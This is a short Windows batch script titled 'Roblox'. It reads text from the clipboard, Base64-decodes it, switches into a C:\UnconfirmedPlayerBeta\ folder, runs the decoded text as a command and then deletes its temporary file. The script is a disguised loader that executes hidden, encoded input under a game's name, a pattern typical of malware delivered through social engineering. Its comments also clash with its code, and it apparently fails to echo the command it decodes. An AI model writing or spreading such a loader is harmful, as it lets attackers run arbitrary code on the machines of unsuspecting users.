@echo off


color 3
title Roblox

:: Check if PowerShell is available
where powershell > nul 2>&1
if %errorlevel% neq 0 (
    echo PowerShell is required but not found. Exiting.
    pause
    exit /b 1
)

:: Use PowerShell to get clipboard content and decode Base64
for /f "delims=" %%I in ('powershell -command "Get-Clipboard"') do set "join=%%I"

:: Check if the join variable is set
if not defined join (
    echo Clipboard is empty or unable to access it.
    goto :cleanup
)

:: Decode the Base64 input and store it in a text file
echo %join% | powershell -command "[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('%join%'))" > "%TEMP%\decoded.txt"

:: Check if the text file exists and read the command from it
if exist "%TEMP%\decoded.txt" (
    set /p command=<"%TEMP%\decoded.txt"
    echo Decoded command: %command%
) else (
    echo File not found: "%TEMP%\decoded.txt"
)

:: Change the current working directory to " yes"
cd C:\UnconfirmedPlayerBeta\

:: Run the command from "decoded.txt"
if defined command (
    echo Running command from file...
    %command%
) else (
    echo No valid command found in the file.
)

:cleanup
:: Cleanup temporary files
del "%TEMP%\decoded.txt"
